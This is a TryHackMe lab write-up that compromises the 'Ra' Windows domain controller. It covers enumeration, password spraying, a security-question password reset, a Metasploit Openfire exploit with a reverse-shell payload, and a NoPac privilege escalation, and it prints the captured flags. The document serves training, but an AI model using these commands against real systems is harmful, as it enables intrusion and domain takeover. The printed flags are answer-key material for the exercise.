# Ra — TryHackMe Write-up

> **Platform:** TryHackMe  
> **Operating System:** Windows  
> **Primary Focus:** Active Directory, Windows Enumeration, Initial Access, Privilege Escalation  
> **Domain:** `windcorp.thm`  
> **Domain Controller:** `FIRE`

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [SMB Enumeration](#2-smb-enumeration)
3. [Kerberos Enumeration](#3-kerberos-enumeration)
4. [Web Application Enumeration](#4-web-application-enumeration)
5. [Initial Access](#5-initial-access)
6. [Internal Reconnaissance](#6-internal-reconnaissance)
7. [Active Directory Enumeration](#7-active-directory-enumeration)
8. [Privilege Escalation — NoPac](#8-privilege-escalation--nopac)
9. [Flags](#9-flags)
10. [Lessons Learned](#10-lessons-learned)

---

# 1. Reconnaissance

## 1.1 Port Scanning — Nmap

The first step was to identify exposed services and determine the potential attack surface.

```bash
sudo nmap -sS -Pn -T2 --randomize-hosts \
-p 53,80,88,135,139,389,443,445,464,593,636,3268,3269,3389,5985,5986 \
<IP> -oN stealth_ad.txt
```

### Scan Results

```text
PORT     STATE    SERVICE
53/tcp   open     domain
80/tcp   open     http
88/tcp   open     kerberos-sec
135/tcp  open     msrpc
139/tcp  open     netbios-ssn
389/tcp  open     ldap
443/tcp  open     https
445/tcp  open     microsoft-ds
464/tcp  open     kpasswd5
593/tcp  open     http-rpc-epmap
636/tcp  open     ldapssl
3268/tcp open     globalcatLDAP
3269/tcp open     globalcatLDAPssl
3389/tcp open     ms-wbt-server
5985/tcp open     wsman
5986/tcp filtered wsmans
```

### Attack Surface Analysis

The exposed services strongly suggest an Active Directory environment.

| Service | Port | Significance |
|---|---:|---|
| DNS | 53 | Domain name resolution |
| HTTP / HTTPS | 80 / 443 | Web application discovery |
| Kerberos | 88 / 464 | Domain authentication |
| MSRPC | 135 | Windows RPC services |
| NetBIOS | 139 | Legacy network sharing |
| LDAP | 389 / 636 | Active Directory directory services |
| SMB | 445 | File sharing and domain enumeration |
| Global Catalog | 3268 / 3269 | Forest-wide directory queries |
| RDP | 3389 | Remote desktop access |
| WinRM | 5985 / 5986 | Remote Windows administration |

**Initial observations:**

- LDAP (389) and Global Catalog (3268) indicate an Active Directory environment.
- Kerberos (88) provides an opportunity for user enumeration and authentication-related attacks.
- SMB (445) is a potential source of domain and file-sharing information.
- WinRM (5985) and RDP (3389) may provide remote access if valid credentials are discovered.

SMB signing was subsequently reported as enabled, making traditional SMB relay attacks less promising.

---

# 2. SMB Enumeration

## 2.1 Anonymous Share Enumeration

The first objective was to determine whether SMB allowed anonymous access and whether any shared directories could be accessed without credentials.

```bash
smbclient -L //10.112.136.132 -N
```

Options:

- `-L` — List available shares.
- `-N` — Do not request a password.

### Output

```text
Anonymous login successful

Sharename       Type      Comment
---------       ----      -------

Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.112.136.132 failed:
NT_STATUS_RESOURCE_NAME_NOT_FOUND

Unable to connect with SMB1 -- no workgroup available
```

Anonymous authentication was accepted, but no shares were returned.

The SMB1 workgroup enumeration error did not necessarily indicate that SMB2/SMB3 was unavailable.

## 2.2 NetExec — SMB Enumeration

Next, NetExec was used to identify the domain and inspect SMB configuration.

```bash
netexec smb 10.112.136.132 -u '' -p '' --shares
```

Options:

- `smb` — Use SMB protocol.
- `-u '' -p ''` — Attempt authentication with empty credentials.
- `--shares` — Enumerate available shares.

### Output

```text
SMB  10.112.136.132  445  FIRE  [*] Windows 10 / Server 2019 Build 17763 x64
(name:FIRE) (domain:windcorp.thm)
(signing:True) (SMBv1:None) (Null Auth:True)

SMB  10.112.136.132  445  FIRE  [+] windcorp.thm\:
SMB  10.112.136.132  445  FIRE  [-] Error enumerating shares:
STATUS_ACCESS_DENIED
```

### Important Findings

- **Hostname:** `FIRE`
- **Domain:** `windcorp.thm`
- **SMB signing:** Enabled
- **SMBv1:** Disabled
- **Null authentication:** Accepted
- **Share enumeration:** Denied

SMB signing being enabled reduces the feasibility of traditional SMB relay attacks, provided signing is required by the server.

## 2.3 Configure Local DNS Resolution

To simplify subsequent enumeration, the target domain was added to the local hosts file.

```bash
sudo nano /etc/hosts
```

Add:

```text
10.112.136.132 windcorp.thm fire.windcorp.thm fire
```

## 2.4 Attempt to Access NETLOGON Anonymously

```bash
smbclient //windcorp.thm/NETLOGON -N
```

### Output

```text
Anonymous login successful
Anonymous login successful
tree connect failed: NT_STATUS_ACCESS_DENIED
```

Anonymous authentication was possible, but access to the NETLOGON share was denied.

---

# 3. Kerberos Enumeration

## 3.1 Username Enumeration — Kerbrute

Kerbrute was used to identify valid domain accounts through Kerberos username enumeration.

Download and configure:

```bash
wget https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64 -O kerbrute

chmod +x kerbrute
```

Run enumeration:

```bash
./kerbrute userenum \
--domain windcorp.thm \
--dc 10.112.136.132 \
/usr/share/wordlists/metasploit/namelist.txt
```

### Output

```text
2026/06/14 06:11:44 > Using KDC(s):
2026/06/14 06:11:44 > 10.112.136.132:88

2026/06/14 06:11:44 > [+] VALID USERNAME: administrator@windcorp.thm
2026/06/14 06:11:46 > [+] VALID USERNAME: edward@windcorp.thm

2026/06/14 06:11:49 > Done! Tested 1909 usernames (2 valid)
in 4.259 seconds
```

**Discovered accounts:**

- `administrator`
- `edward`

## 3.2 AS-REP Roasting

AS-REP Roasting was attempted to identify accounts configured with the `UF_DONT_REQUIRE_PREAUTH` attribute.

Such accounts may allow an attacker to request an AS-REP response without prior Kerberos pre-authentication.

Create a username list:

```bash
echo "administrator" > users.txt
echo "edward" >> users.txt
```

Run Impacket:

```bash
impacket-GetNPUsers windcorp.thm/ \
-dc-ip 10.112.136.132 \
-usersfile users.txt \
-format hashcat \
-outputfile hashes.txt
```

### Output

```text
[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User edward doesn't have UF_DONT_REQUIRE_PREAUTH set
```

**Result:** Neither discovered account was vulnerable to AS-REP Roasting.

## 3.3 LDAP Anonymous Enumeration

An initial anonymous LDAP query was attempted:

```bash
ldapsearch -H ldap://10.112.136.132 \
-x \
-b "dc=windcorp,dc=thm" \
-s base
```

### Output

```text
search: 2
result: 1 Operations error

text: 000004DC: LdapErr: DSID-0C090A57,
comment: In order to perform this operation
a successful bind must be completed on the connection.
data 0, v4563
```

The LDAP server required a successful bind before allowing the requested operation.

---

# 4. Web Application Enumeration

## 4.1 Password Spraying — Initial Attempts

Before discovering the web application's functionality, a basic password spraying attempt was performed using the previously identified accounts.

```bash
netexec smb windcorp.thm \
-u users.txt \
-p users.txt \
--continue-on-success
```

### Output

```text
SMB  administrator:administrator STATUS_LOGON_FAILURE
SMB  edward:administrator STATUS_LOGON_FAILURE
SMB  administrator:edward STATUS_LOGON_FAILURE
SMB  edward:edward STATUS_LOGON_FAILURE
```

No valid credentials were identified.

## 4.2 Website Investigation

The main website was accessible at:

```text
http://windcorp.thm/
```

Inspecting the HTML source revealed a list of users associated with the domain.

The page contained XMPP references pointing to:

```text
fire.windcorp.thm:9090
```

Example:

```html
<li>
  <img src="http://fire.windcorp.thm:9090/plugins/presence/status?jid=organicfish718@fire.windcorp.thm">
  <a href="xmpp:organicfish718@fire.windcorp.thm">Antonietta Vidal</a>
</li>
```

This exposed usernames and associated employee names.

## 4.3 Discovered Users

The following accounts were collected from the website:

| Username | Associated Name |
|---|---|
| `organicfish718` | Antonietta Vidal |
| `organicwolf509` | Britney Palmer |
| `tinywolf424` | Brittany Cruz |
| `angrybird253` | Carla Meyer |
| `buse` | Buse Candan |
| `Edeltraut` | Edeltraut Daub |
| `Edward` | Edward Lewis |
| `Emile` | Emile Lavoie |
| `tinygoose102` | Emile Henry |
| `brownostrich284` | Emily Anderson |
| `sadswan869` | Hemmo Boschma |
| `goldencat416` | Isabella Hughes |
| `whiteleopard529` | Isra Saur |
| `happymeercat399` | Jackson Vasquez |
| `orangegorilla428` | Jaqueline Dittmer |

These usernames were added to the enumeration list.

## 4.4 Openfire Discovery

Further investigation of port 9090 revealed an Openfire administration interface.

```text
http://windcorp.thm:9090
```

Identified version:

```text
Openfire 4.5.1
```

The version was associated with:

```text
CVE-2023-32315
```

This became another potential attack vector.

## 4.5 Openfire — Metasploit Investigation

The following module was investigated:

```text
exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315
```

Initial configuration:

```text
search openfire

use exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315

set RHOSTS 10.112.136.132
set LHOST <YOUR_IP>
set PAYLOAD java/meterpreter/reverse_tcp
```

### Initial Output

```text
[*] Started reverse TCP handler
[*] Running automatic check

[+] The target appears to be vulnerable.
Openfire version is 4.5.1

[*] Grabbing the cookies.
[*] JSESSIONID=...
[*] csrf=...

[*] Adding a new admin user.
[*] Logging in with admin user "..." and password "..."

[-] Exploit aborted due to failure: no-access:
Login is not successful.

[*] Exploit completed, but no session was created.
```

**Result:** The version check indicated a potentially vulnerable target, but exploitation did not produce a session.

This was recorded as an unsuccessful exploitation attempt, not confirmed initial access.

## 4.6 Path Traversal Investigation

Several possible path traversal URLs were tested.

```text
http://10.112.136.132:9090/login.jsp?url=%2Fuser-create.jsp
```

Result: Login page.

Second attempt:

```text
/setup/setup-s/%2E%2E/%2E%2E/user-create.jsp
```

Result: Login page.

Third attempt:

```text
http://10.112.136.132:9090/setup/setup-s/%252e%252e/%252e%252e/user-create.jsp
```

Result:

```text
HTTP ERROR 404
```

No successful path traversal was established during these attempts.

## 4.7 Gobuster — Directory Enumeration

Directory and file discovery was performed against the main web server.

```bash
gobuster dir \
-u http://10.112.136.132/ \
-w /usr/share/wordlists/dirb/common.txt \
-t 10 \
-x asp,txt,log,bak,xml \
-o web_scan.txt
```

### Discovered Resources

```text
check.asp       (Status: 200) [Size: 971]
css             (Status: 301)
img             (Status: 301)
index.html      (Status: 200) [Size: 11334]
vendor          (Status: 301)
```

The discovery of `check.asp` was particularly interesting because it suggested the presence of server-side ASP functionality.

---

# 5. Initial Access

## 5.1 Password Reset Functionality

Investigating the password reset functionality revealed an HTML form.

The form submitted user information and security-question answers to `check.asp`.

### HTML Source

```html
<div class="jumbotron" style="height:100vh;">
  <h1 class="display-4">Reset password</h1>

  <form method="POST" action="check.asp">
    <table border=0>
      <tr>
        <td>Username: </td>
        <td><input type="text" name="username"/></td>

        <td>
          <select name="question">
            <option value="1">What is your mothers maiden name?</option>
            <option value="2">What was your first grade teachers name?</option>
            <option value="3">What is/was your favorite pets name?</option>
            <option value="4">What make was your first car?</option>
          </select>
        </td>

        <td><input type="text" name="secret"/></td>

        <td>
          <input type="submit" value="Reset"/>
        </td>
      </tr>
    </table>
  </form>
</div>
```

The form accepted three important parameters:

- `username`
- `question`
- `secret`

This introduced a potential OSINT-based route to account recovery.

## 5.2 OSINT — Identifying Security Question Answers

While investigating the website's image directory, the following image was discovered:

```text
http://windcorp.thm/img/lilyleAndSparky.jpg
```

Associated text:

> "Lily Levesque: I love being able to bring my best friend to work with me!"

The image and accompanying text revealed a possible relationship between the user and a pet.

**Collected information:**

```text
Username: lilyle
Pet name: Sparky
Security question: 3
```

The security question was:

```text
What is/was your favorite pets name?
```

This information provided the answer needed to interact with the password reset functionality.

## 5.3 Password Reset

The following POST request was submitted:

```bash
curl -X POST \
-d "username=lilyle&question=3&secret=Sparky" \
http://10.112.136.132/check.asp -i
```

### Response

```html
<h4 class='display-3'>
Your password has been reset to:
<b>ChangeMe#1234</b>
<br>
</h4>

Remember to change it after logging in!
```

<details>
<summary><strong>Recovered credentials</strong></summary>

```text
Username: lilyle
Password: ChangeMe#1234
Domain: windcorp.thm
```

</details>

**Result:** The password reset functionality provided valid credentials for the account `lilyle`.

This was the initial access breakthrough.

## 5.4 Validate Credentials — NetExec

Before attempting remote access, the credentials were validated against SMB.

```bash
netexec smb 10.112.136.132 \
-u 'lilyle' \
-p 'ChangeMe#1234'
```

### Output

```text
SMB  10.112.136.132  445  FIRE  [*] Windows 10 / Server 2019 Build 17763 x64

SMB  10.112.136.132  445  FIRE  [+] windcorp.thm\lilyle:ChangeMe#1234
```

<badge>Valid credentials confirmed</badge>

## 5.5 Attempt WinRM Access

With valid credentials available, remote PowerShell access was attempted.

```bash
evil-winrm -i 10.112.136.132 \
-u 'lilyle' \
-p 'ChangeMe#1234'
```

### Output

```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation.

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\> whoami

Error: An error of type WinRM::WinRMAuthorizationError happened,
message is WinRM::WinRMAuthorizationError

Error: Exiting with code 1
```

Although the credentials were valid for SMB, they did not provide the required authorization for WinRM.

This demonstrated that valid domain credentials do not automatically grant access to every remote management service.

## 5.6 Attempt to Change the Password Through SMB

```bash
smbpasswd -r 10.112.136.132 -U lilyle
```

The password change was rejected:

```text
machine 10.112.136.132 rejected the password change:
Error was: The transport connection is now disconnected.
```

No successful password change was achieved through this method.

---

# 6. Internal Reconnaissance

## 6.1 Enumerating SMB Shares With Valid Credentials

The next step was to enumerate accessible shares using the recovered account.

```bash
netexec smb 10.112.136.132 \
-u 'lilyle' \
-p 'ChangeMe#1234' \
--shares
```

### Output

```text
SMB  10.112.136.132  445  FIRE  [+] windcorp.thm\lilyle:ChangeMe#1234

SMB  10.112.136.132  445  FIRE  [*] Enumerated shares

Share       Permissions     Remark
-----       -----------     ------
ADMIN$                      Remote Admin
C$                          Default share
IPC$        READ            Remote IPC
NETLOGON    READ            Logon server share
Shared      READ
SYSVOL      READ            Logon server share
Users       READ
```

Two particularly interesting shares were identified:

- `Shared`
- `Users`

Both allowed read access.

## 6.2 Exploring the Shared Directory

Connect to the share:

```bash
smbclient //10.112.136.132/Shared \
-U 'lilyle%ChangeMe#1234'
```

List its contents:

```text
smb: \> ls

Flag 1.txt
spark_2_8_3.deb
spark_2_8_3.dmg
spark_2_8_3.exe
spark_2_8_3.tar.gz
```

### Discovered Files

| File | Description |
|---|---|
| `Flag 1.txt` | First flag |
| `spark_2_8_3.deb` | Linux Spark package |
| `spark_2_8_3.dmg` | macOS Spark package |
| `spark_2_8_3.exe` | Windows Spark package |
| `spark_2_8_3.tar.gz` | Spark archive |

**Interesting observation:** The presence of several Spark installation packages was noteworthy because Openfire and XMPP had already been identified during web enumeration.

The original objective was to investigate the `spark.properties` database.

## 6.3 Exploring the Users Share

Connect:

```bash
smbclient //10.112.136.132/Users \
-U 'lilyle%ChangeMe#1234'
```

The share contained multiple user directories.

### Relevant Directories

```text
Administrator
angrybird
berg
bluefrog579
brittanycr
brownostrich284
buse
edward
freddy
garys
goldencat416
goldenwol
happ
happyme
Luis
orga
organicf
organicfish718
pete
purplecat
purplepanda
sadswan
sheela
silver
smallf
spiff
tinygoos
whiteleopard
```

Several directory names appeared to correspond to the usernames discovered earlier.

## 6.4 Checking Individual User Directories

### Buse

```text
smb: \> cd buse
smb: \buse\> ls

NT_STATUS_ACCESS_DENIED listing \buse\*
```

Access was denied.

### tinygoose102

The directory appeared under the shortened name `tinygoos`.

```text
smb: \> cd \tinygoos
smb: \tinygoos\> ls
```

Output:

```text
.
..
```

The directory was accessible, but contained no visible files.

Associated account:

```text
Emile Henry
tinygoose102@fire.windcorp.thm
```

### Other User Directories

Additional checks:

```text
smb: \> cd goldencat416
smb: \goldencat416\> ls

NT_STATUS_ACCESS_DENIED
```

```text
smb: \> cd organicfish718
smb: \organicfish718\> ls

NT_STATUS_ACCESS_DENIED
```

```text
smb: \> cd sadswan869
smb: \sadswan869\> ls

NT_STATUS_ACCESS_DENIED
```

**Result:** Access to several individual user directories was restricted.

## 6.5 Authenticated LDAP Enumeration

After obtaining valid credentials, LDAP enumeration was revisited using an authenticated bind.

Initial command:

```bash
ldapsearch -H ldap://10.112.136.132 \
-x \
-D "lilyle@windcorp.thm" \
-w "ChangeMe#1234" \
-b "dc=windcorp,dc=thm" \
"(objectClass=user)" \
description sAMAccountName |
grep -E "sAMAccountName|description" -A 1
```

The query returned numerous accounts, including invalid or irrelevant entries.

A more focused query was then used:

```bash
ldapsearch -H ldap://10.112.136.132 \
-x \
-D "lilyle@windcorp.thm" \
-w "ChangeMe#1234" \
-b "dc=windcorp,dc=thm" \
"(objectClass=user)" \
description sAMAccountName |
grep -B 1 -A 2 "description:"
```

### Relevant Output

```text
dn: CN=Administrator,CN=Users,DC=windcorp,DC=thm

description: Built-in account for administering the computer/domain

sAMAccountName: Administrator
```

```text
dn: CN=Guest,CN=Users,DC=windcorp,DC=thm

description: Built-in account for guest access to the computer/domain

sAMAccountName: Guest
```

```text
dn: CN=krbtgt,CN=Users,DC=windcorp,DC=thm

description: Key Distribution Center Service Account

sAMAccountName: krbtgt
```

The authenticated LDAP connection was successful and allowed directory information to be queried.

---

# 7. Active Directory Enumeration

## 7.1 Expanded AS-REP Roasting

With the larger username list collected from the website, AS-REP Roasting was attempted again.

Create the list:

```bash
nano users.txt
```

Contents:

```text
administrator
edward
organicfish718
angrybird253
buse
edeltraut
emile
tinygoose102
brownostrich284
sadswan869
goldencat416
whiteleopard529
happymeercat399
orangegorilla428
```

Run:

```bash
impacket-GetNPUsers windcorp.thm/ \
-dc-ip 10.112.136.132 \
-usersfile users.txt \
-format hashcat \
-outputfile hashes.txt
```

### Results

```text
[-] User administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User edward doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User organicfish718 doesn't have UF_DONT_REQUIRE_PREAUTH set

[-] Kerberos SessionError:
KDC_ERR_C_PRINCIPAL_UNKNOWN (Client not found in Kerberos database)

[-] Kerberos SessionError:
KDC_ERR_C_PRINCIPAL_UNKNOWN (Client not found in Kerberos database)

[-] User angrybird253 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User buse doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User edeltraut doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User emile doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User tinygoose102 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User brownostrich284 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sadswan869 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User goldencat416 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User whiteleopard529 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User happymeercat399 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User orangegorilla428 doesn't have UF_DONT_REQUIRE_PREAUTH set
```

Two usernames did not register during this enumeration:

```text
organicwolf509
tinywolf424
```

No AS-REP hashes were successfully obtained.

## 7.2 Additional Password Spraying

Another password spraying attempt was performed using the discovered username list and a common password candidate.

```bash
netexec smb 10.112.136.132 \
-u users.txt \
-p 'Password123!' \
--continue-on-success
```

### Result

All tested accounts returned:

```text
STATUS_LOGON_FAILURE
```

No additional valid credentials were discovered.

## 7.3 BloodHound Collection

BloodHound was used to collect Active Directory information and identify potential relationships and privilege escalation paths.

Install:

```bash
pip3 install bloodhound --break-system-packages
```

Run collection:

```bash
bloodhound-python \
-u 'lilyle' \
-p 'ChangeMe#1234' \
-d windcorp.thm \
-dc fire.windcorp.thm \
-ns 10.112.136.132 \
-c All
```

### Output

```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)

INFO: Found AD domain: windcorp.thm
INFO: Getting TGT for user
INFO: Connecting to LDAP server: fire.windcorp.thm

INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Found 4762 users
INFO: Found 62 groups
INFO: Found 2 gpos
INFO: Found 6 ous
INFO: Found 19 containers
INFO: Found 0 trusts

INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: Fire.windcorp.thm
INFO: Done in 00M 20S
```

### Important Findings

The collection successfully identified:

- 1 domain
- 1 forest domain
- 1 computer
- 4,762 users
- 62 groups
- 2 Group Policy Objects
- 6 Organizational Units
- 19 containers
- 0 trusts

The collected data could subsequently be imported into BloodHound for relationship analysis.

## 7.4 Kerberoasting

Kerberoasting was also investigated to identify service accounts with registered Service Principal Names (SPNs).

```bash
impacket-GetUserSPNs \
windcorp.thm/lilyle:ChangeMe#1234 \
-dc-ip 10.112.136.132 \
-request \
-outputfile krb_tickets.txt
```

### Output

```text
Impacket v0.14.0.dev0

No entries found!
```

No Kerberoastable accounts were identified through this query.

---

# 8. Privilege Escalation — NoPac

## 8.1 Initial NoPac Vulnerability Check

NoPac was investigated using NetExec's vulnerability-checking module.

NoPac is associated with two Active Directory vulnerabilities:

- CVE-2021-42278
- CVE-2021-42287

These vulnerabilities involve weaknesses in Active Directory computer account handling and Kerberos authentication.

The combination can potentially allow privilege escalation to Domain Administrator.

Run:

```bash
netexec smb 10.112.136.132 \
-u 'lilyle' \
-p 'ChangeMe#1234' \
-M nopac
```

### Output

```text
SMB  10.112.136.132  445  FIRE  [*] Windows 10 / Server 2019 Build 17763 x64

SMB  10.112.136.132  445  FIRE  [+] windcorp.thm\lilyle:ChangeMe#1234

NOPAC  10.112.136.132  445  FIRE  TGT with PAC size 1444
NOPAC  10.112.136.132  445  FIRE  TGT without PAC size 703

NOPAC  10.112.136.132  445  FIRE  VULNERABLE

NOPAC  10.112.136.132  445  FIRE  Next step:
https://github.com/Ridter/noPac
```

<badge color="success">NoPac vulnerability confirmed</badge>

The target was identified as vulnerable.

## 8.2 Preparing NoPac

Clone the repository:

```bash
sudo git clone https://github.com/Ridter/noPac.git /opt/noPac
```

Configure permissions:

```bash
sudo chown -R $USER:$USER /opt/noPac

cd /opt/noPac
```

Create a Python virtual environment:

```bash
python3 -m venv venv
source venv/bin/activate
```

Install dependencies:

```bash
pip install --upgrade pip
pip install -r requirements.txt
```

Additional dependency configuration used during setup:

```bash
pip install setuptools
pip install --force-reinstall setuptools==81.0.0
```

## 8.3 Exploitation

With the environment configured, the NoPac exploit was executed.

```bash
cd /opt/noPac
source venv/bin/activate

python3 noPac.py \
windcorp.thm/lilyle:'ChangeMe#1234' \
-dc-ip 10.112.136.132 \
-dc-host fire \
--impersonate administrator \
-shell \
-use-ldap
```

The attack targeted the Domain Controller and requested impersonation of the Administrator account.

<badge color="success">Exploitation successful</badge>

## 8.4 Domain Administrator Access

The exploit successfully provided an elevated shell.

```text
C:\Windows\system32>
```

At this stage, the environment was accessible with elevated privileges.

The next step was to locate the remaining flags.

---

# 9. Flags

## 9.1 Administrator Flag — Flag 3

The first attempt used a filename containing a space:

```cmd
type "C:\Users\Administrator\Desktop\Flag 3.txt"
```

Output:

```text
The system cannot find the file specified.
```

The correct filename was `Flag3.txt`, without a space.

```cmd
type "C:\Users\Administrator\Desktop\Flag3.txt"
```

### Flag 3

```text
THM{ba3a2bff2e535b514ad760c283890faae54ac2ef}
```

## 9.2 Buse User Flag — Flag 2

The next step was to inspect Buse's desktop.

```cmd
dir C:\Users\buse\Desktop
```

### Output

```text
Directory of C:\Users\buse\Desktop

05/07/2020  03:01 AM    <DIR>          .
05/07/2020  03:00 AM    <DIR>          Also stuff
05/02/2020  11:53 AM                45 Flag 2.txt
05/01/2020  08:33 AM                37 Notes.txt
05/07/2020  02:58 AM    <DIR>          Stuff
```

Read the flag:

```cmd
type "C:\Users\buse\Desktop\Flag 2.txt"
```

### Flag 2

```text
THM{6f690fc72b9ae8dc25a24a104ed804ad06c7c9b1}
```

---

## Flag Summary

| Flag | Location | Status |
|---|---|---|
| Flag 1 | `Shared/Flag 1.txt` | Located in SMB share |
| Flag 2 | `C:\Users\buse\Desktop\Flag 2.txt` | Captured |
| Flag 3 | `C:\Users\Administrator\Desktop\Flag3.txt` | Captured |

**Note:** Flag 1 was discovered in the `Shared` directory, but its contents were not included in the original notes.

---

# 10. Lessons Learned

This machine demonstrated several important Active Directory and Windows penetration testing concepts.

### Enumeration

- Identifying Active Directory services through Nmap.
- Enumerating SMB shares and domain configuration.
- Discovering usernames through web application source code.
- Performing Kerberos username enumeration with Kerbrute.
- Using LDAP for authenticated directory queries.

### Initial Access

- Investigating password reset functionality.
- Combining OSINT with security-question answers.
- Validating recovered credentials across different services.
- Understanding the difference between authentication and authorization.

### Active Directory

- Testing for AS-REP Roasting.
- Investigating Kerberoastable accounts.
- Collecting domain information with BloodHound.
- Identifying vulnerable Domain Controller configurations.

### Privilege Escalation

- Identifying NoPac vulnerabilities.
- Understanding CVE-2021-42278 and CVE-2021-42287.
- Using an identified Active Directory weakness to obtain elevated access.

---

<p align="center">
  <sub>0xkaythas · TryHackMe · Active Directory Research</sub>
</p>

